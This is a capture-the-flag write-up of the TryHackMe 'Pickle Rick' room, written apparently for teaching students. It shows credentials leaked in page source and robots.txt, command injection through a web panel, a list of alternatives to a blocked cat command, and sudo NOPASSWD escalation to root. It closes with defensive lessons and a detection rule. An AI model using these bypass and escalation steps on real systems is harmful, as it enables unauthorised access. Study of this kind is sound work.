# Pickle Rick — TryHackMe

| Field | Value |
|---|---|
| Platform | TryHackMe |
| Difficulty | Easy (free room) |
| Category | Web → Linux PE |
| Date solved | 2024-02-21 |
| Time spent | ~45m |
| Author | Sofia Dubchak (KPI ФТІ Cybersecurity '25) |

## Going in

Pickle Rick is the warm-up room everyone in our KPI club uses for first-time CTF participants. We'd booked a Saturday "intro to CTF" session and I wanted to walk through it once myself before the new first-years showed up, so I could explain the moves cleanly. Free room, web-only, three flags. Forty-five minutes max if you don't get distracted.

The educational goals I expected to demo for the club:
1. Always check page source.
2. Always check `robots.txt`.
3. Command injection through a "search" or "exec" web field is a real pattern.
4. When a filter blocks one binary, find an equivalent.

## Recon

```bash
sudo nmap -p- -sC -sV -oN nmap-prick $IP
```

Two services, the predictable easy-room shape:

```
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
```

Browse to port 80. A meme-themed page about Rick getting transformed into a pickle. Page source first:

```bash
curl -s http://$IP/ | grep -i 'note\|user\|pass\|todo'
```

Found it on first try:

```html
<!--
Note to self, remember username:
R1ckRul3s
-->
```

Username R1ckRul3s — first easy win. Now `robots.txt`:

```bash
curl -s http://$IP/robots.txt
# Wubbalubbadubdub
```

Single word. That's not a path; that's clearly a password (you don't put a noise-word in a real robots.txt). Pair with the username we already have.

Look for a login page — `/login.php`:

```bash
curl -sI http://$IP/login.php
# 200 OK
```

Login with `R1ckRul3s` / `Wubbalubbadubdub` → admin panel.

## Foothold — command injection in the admin panel

The admin panel has a "Commands" page that takes a string and runs it. The intent is clearly something like:

```php
exec("ls " . $_POST['command']);  // or similar
```

Try it:

```
input: ls
output: clue.txt  index.html  Sup3rS3cretPickl3Ingred.txt
```

OK so it's running shell commands. Read the first ingredient:

```
input: cat clue.txt
output: Look around the file system for the other ingredient.
```

(Or some variant — the file existence varies between platform versions.)

When I tried `cat Sup3rS3cretPickl3Ingred.txt`:

```
output: (blank)
```

Tried just `cat`:

```
output: (blank again)
```

The `cat` command is blocked. OK, fine — there's a denylist filter. The educational beat for the club is "if `cat` is filtered, what else reads files?". My short list:

- `tac` — like cat but reverse-order; usually not filtered because the denylist authors forget it.
- `tail` / `head` — read trailing or leading bytes; with `-n +1` you read the whole file.
- `less` / `more` — pagers, but they need a TTY to be useful interactively; they still read the file.
- `awk '{print}'` — awk's default print loop dumps every line.
- `nl` — number lines and print.
- `od -c` — octal dump; readable for ASCII content.
- `xxd` — hex dump.
- `strings` — extracts printable strings.
- `grep "" file` — every line matches empty pattern.
- `vi/vim/view -c '%p' -c 'q!' file` — print all then quit, redirect stdout.
- `python3 -c 'print(open("file").read())'` — language-runtime fallback.

Picked `tail`:

```
input: tail -n +1 Sup3rS3cretPickl3Ingred.txt
output: <first ingredient>
```

First flag.

## Continuing — find the other ingredients

Iterate filesystem search:

```
input: find / -name 'second*' 2>/dev/null
output: (path)

input: find / -name 'third*' 2>/dev/null
output: /root/3rd.txt
```

The second ingredient is in a writable user dir (readable as `www-data`). The third is in `/root/` — needs root.

```
input: tail -n +1 /home/rick/second_ingredient_or_something.txt
output: <second ingredient>
```

Second flag.

## Privilege escalation — sudo NOPASSWD

Try `sudo -l` through the web shell:

```
input: sudo -l
output: User www-data may run the following commands on this server:
        (ALL) NOPASSWD: ALL
```

That's the most permissive sudo configuration possible. It's a meme-tier easy room — clearly meant for the educational moment of "this is how generous sudoers entries get exploited":

```
input: sudo tail -n +1 /root/3rd.txt
output: <third ingredient>
```

Third flag. Done.

## What I learned

I made myself a "cat-substitutes" cheatsheet after this room and added it to my linux-ir-cheatsheet repo. The general lesson for blue-team contexts:

**1. Denylist-based input filtering against arbitrary command execution is fundamentally weak.** "Block `cat`" as a security control protects exactly nothing — the attacker has every other file-reading utility available. The only correct fix in this category of vulnerability is **don't shell out from web input at all**: use language-native file APIs (`open()`, `Path.read_text()`, `fs.readFile`, etc.) and treat the input string as data, not a command.

For SOC detection: alerts that fire on "cat" being blocked are alerts that fire on the wrong layer. You want process-tree alerts on `apache` / `nginx` / `php-fpm` parenting unexpected children — `tail`, `awk`, `find`, `nl`, `python3`, `sh`, `bash` — regardless of which one fires.

A small Suricata/Falco-shaped detection rule:

```
alert process: name in [tail, head, tac, awk, nl, od, xxd, strings, less, more, vi]
              parent in [apache2, php-fpm, nginx, gunicorn, node]
              user = "www-data"
```

That fires on the symptom (web-process spawning file-reading tool) regardless of which tool was used.

**2. Always check page source + `robots.txt` first.** Two HTTP requests, two free credentials. For real web pentests this almost never happens; for CTF easy-room teaching it's the right starting beat because it teaches "always look at what's already public" before reaching for tooling.

## Things I tried that didn't work

- **Got hung up trying `nc` for a reverse shell** before remembering this room is bounded by the web command-runner — just iterating commands through the panel is faster than upgrading to a shell.
- **Forgot the `tail -n +1` flag** initially, used `tail -100`, got the last 100 lines instead of the whole file. (Made me realise: `head -c 99999999` or `tail -n +1` are the canonical "give me the whole file" forms in cat-substitute world.)

## Reference

After Pickle Rick I added a `cat-substitutes.md` to my own cheatsheet repo with the full list. Useful classroom artefact when teaching "filter bypass" concepts to first-years.

Genuinely good "first CTF" room for new students. The three flags map cleanly onto three distinct lessons (recon, command injection, sudoers PE) and the difficulty curve is gentle.
